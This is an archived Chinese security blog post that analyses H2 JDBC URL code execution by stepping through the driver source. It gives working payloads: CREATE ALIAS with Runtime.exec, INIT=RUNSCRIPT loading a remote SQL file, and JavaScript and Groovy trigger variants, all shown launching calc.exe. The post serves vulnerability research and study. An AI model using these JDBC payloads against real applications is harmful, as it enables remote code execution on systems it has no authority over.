---
title: H2-JDBC-Attack
author: curlysean
blog_name: CurlySean's Blog
blog_url: https://curlysean.github.io/
source_url: https://curlysean.github.io/2025/08/15/H2-JDBC-Attack
published_at: '2025-08-15'
archived_at: '2027-01-02'
category: 01-web-security
tags:
- JDBC
summary: 这里是 CurlySean 的个人技术博客，记录漏洞研究、代码审计与攻防实践，整理可以复现、验证与继续推演的技术细节。
license: 版权归原作者所有
content_hash: sha256:8c2d095dd86063b67880056cfb8ae146d803381e08927e27c24b7e6b4169f120
---

> **原文标题**：H2-JDBC-Attack
> **作者 / 博客**：curlysean（[CurlySean's Blog](https://curlysean.github.io/)）
> **原文链接**：<https://curlysean.github.io/2025/08/15/H2-JDBC-Attack>
> **发布日期**：2025-08-15 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

FIELD NOTE / 2025

[Java ↗](/categories/Java/)

ON THIS PAGE

发布2025.08.15

更新2025.08.15

阅读**约 4 分钟**

标签**1**

## 前言

最近看了看了一些数据库驱动，想起来经常利用的H2数据库的驱动，但是还没分析过源码，所以今天来浅析一下

## 漏洞介绍

H2数据库是一款用Java编写的轻量级开源关系型数据库，支持嵌入式和服务器模式。它以其高性能、便捷性和灵活性，广泛应用于开发和测试环境。 h2数据库是纯Java的，因此跨平台使用更加方便。

在使用 H2 数据库进行 JDBC 连接时，攻击者可以在执行初始化SQL语句时，控制执行 Java 代码，从而导致了代码执行漏洞。

## 前置基础

### 环境搭建

从官网<https://www.h2database.com/html/cheatSheet.html>下载h2的jar包，使用如下命令启动WebConsole服务，默认监听8082端口。

```shell
java -cp h2-1.4.200.jar org.h2.tools.Server -web -webAllowOthers -ifNotExists
```

启动后访问，会出现一个连接的页面

![H2-JDBC-Attack](./images/01.webp)

### h2数据库任意命令执行

在H2数据库中，有以下两个命令，支持用户自定义函数：

- CREATE ALIAS
- CREATE TRIGGER

以ALIAS为例，我们可以创建一个shell函数，并且调用它

`$$`符号可以表示无需转义的字符串

```sql
CREATE ALIAS shell AS $$void shell(String s) throws Exception {
java.lang.Runtime.getRuntime().exec(s);
}$$;
SELECT shell('cmd /c calc.exe');
```

执行后成功弹出计算机

![H2-JDBC-Attack](./images/02.webp)

## 代码分析

### 环境搭建

首先创建一个Java项目，导入H2JDBC的依赖，这里我使用的是`1.4.199`版本

```xml
<dependency>
  <groupId>com.h2database</groupId>
  <artifactId>h2</artifactId>
  <version>1.4.199</version>
</dependency>
```

然后创建漏洞触发代码

```java
public class h2Connect {
    public static void main(String[] args) throws Exception {
        Class.forName("org.h2.Driver");
        String simplexp = "jdbc:h2:mem:test";
        java.sql.Connection conn = DriverManager.getConnection(simplexp);
    }
}
```

### 代码分析

我们直接下断点到H2驱动的`connect`方法处，前面先判断URL格式是否符合h2数据库连接的格式，然后调用`JdbcConnection`的构造函数进行创建数据库连接

![H2-JDBC-Attack](./images/03.webp)

跟进`JdbcConnection`的构造函数，调用了`connectEmbeddedOrServer`，其他部分做了一些判断和赋值的简单操作

![H2-JDBC-Attack](./images/04.webp)

![H2-JDBC-Attack](./images/05.webp)

跟进`connectEmbeddedOrServer`方法，这里调用了`org.h2.engine.Engine.createSession`方法

![H2-JDBC-Attack](./images/06.webp)

跟进`createSession`，再跟进`createSessionAndValidate`方法，前面的东西不太需要看，我们只需要跟着传入的参数`var1`即可

![H2-JDBC-Attack](./images/07.webp)

跟进`openSession`中，会从我们的`ConnectionInfo`中获取以下四个参数，这里我们可以利用的参数为`INIT`，因此我们后面跟着var5参数即可

我们在URL中添加INIT参数`INIT=RUNSCRIPT FROM 'http://127.0.0.1:9999/poc.sql'`，继续调试

![H2-JDBC-Attack](./images/08.webp)

在后面会判断var5是否为空若不为空就执行`prepareCommand`和`executeUpdate`方法，这两个方法名一看见就有搞的哈哈哈哈

![H2-JDBC-Attack](./images/09.webp)

在`repareCommand`方法中，执行了对字符串的解析操作，然后调用`executeUpdate`方法，我们跟进查看

解析完SQL字符串后，跟进到`Command#executeUpdate`方法，调用了`this.update`来执行SQL语句

![H2-JDBC-Attack](./images/10.webp)

持续跟进`update`方法，这里首先调用`openInput`方法，读取我们远程的SQL文件，然后逐行执行SQL语句

![H2-JDBC-Attack](./images/11.webp)

在`openInput`方法中，可以看到读取到了远程的文件名

![H2-JDBC-Attack](./images/12.webp)

跟进`execute`方法，这里已经读取到文件内容，并执行SQL语句

![H2-JDBC-Attack](./images/13.webp)

## 漏洞利用

### 出网利用方式

在INIT参数中，只允许执行一条初始化命令，且其中不能包含分号。这时我们可以借助另一个命令`RUNSCRIPT`，该命令通常用于执行一个SQL文件，例如`RUNSCRIPTE FROM './poc.sql'`，在读取文件时，代码中使用了URL类，因此我们可以加载远程SQL文件。

```java
@Override
public InputStream newInputStream() throws IOException {
if (name.matches("[a-zA-Z]{2,19}:.*")) {
    // ...
    // otherwise a URL is assumed
    URL url = new URL(name);
    return url.openStream();
}

FileInputStream in = new FileInputStream(name);
IOUtils.trace("openFileInputStream", name, in);
return in;
}
```

Poc如下

```java
jdbc:h2:mem:test;INIT=RUNSCRIPT FROM 'http://127.0.0.1:9999/poc.sql'
```

将以下内容写入`poc.sql`中，并开启HTTP服务

```sql
CREATE ALIAS EXEC AS 'String shellexec(String cmd) throws java.io.IOException{Runtime.getRuntime().exec(cmd);return "hacker";}';
CALL EXEC('calc')
```

![H2-JDBC-Attack](./images/14.webp)

### 不出网利用方式

在不出网的情况下，我们就无法利用远程读取SQL文件来执行恶意SQL语句了

#### 无额外依赖情况

在没有groovy依赖的情况下，我们该怎么进行不出网的利用呢。

可以用于`javax.script.ScriptEngineManager`创建 `org.h2.api.Trigger` 对象。 `javax.script.ScriptEngineManager`是Java中用于执行脚本的引擎，而Java 8原 生自带了JavaScript的脚本引擎。

在`TriggerObject#loadFromSource`方法中，调用`isJavaxScriptSource`方法判断是否为javascript脚本。如果以`//javascript`或`#ruby`开头，就会被当作javascript脚本

![H2-JDBC-Attack](./images/15.webp)

![H2-JDBC-Attack](./images/16.webp)

poc如下（需要注意`//script`后需要有个换行）

```java
jdbc:h2:mem:test;MODE=MSSQLServer;init=CREATE TRIGGER shell3 BEFORE SELECT ON
INFORMATION_SCHEMA.TABLES AS $$//javascript
java.lang.Runtime.getRuntime().exec('cmd /c calc.exe')
$$
```

![H2-JDBC-Attack](./images/17.webp)

#### 存在Groovy依赖情况

在之前学习groovy脚本执行时，存在沙箱的情况下，我们可以使用AST注解绕过沙箱的检测，在导入`groovy-sql`依赖时，同样我们可以使用AST注解，进行H2JDBC不出网的利用

```xml
<dependency>
  <groupId>org.codehaus.groovy</groupId>
  <artifactId>groovy-sql</artifactId>
  <version>3.0.8</version>
</dependency>
```

会根据是否以`//groovy`或`@groovy`开头，判断是否以groovy脚本执行

![H2-JDBC-Attack](./images/18.webp)

Poc如下

```java
jdbc:h2:mem:test;MODE=MSSQLServer;init=CREATE ALIAS shell2 AS
$$@groovy.transform.ASTTest(value={
    assert java.lang.Runtime.getRuntime().exec("cmd.exe /c calc.exe")
})
def x$$
```

## 小结

相比于之前学习的postgresql和mysql驱动的攻击，感觉H2 JDBC ATTACK的攻击点是利用了H2的语言特性，存在可以自定义函数的功能，导致了这个漏洞

[# JDBC](/tags/JDBC/)

[更新一篇
**Redis未授权**](/2025/08/15/Redis%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE/)
[更早一篇
**基于SqlServer的SQL注入**](/2025/08/14/%E5%9F%BA%E4%BA%8ESqlServer%E7%9A%84SQL%E6%B3%A8%E5%85%A5/)
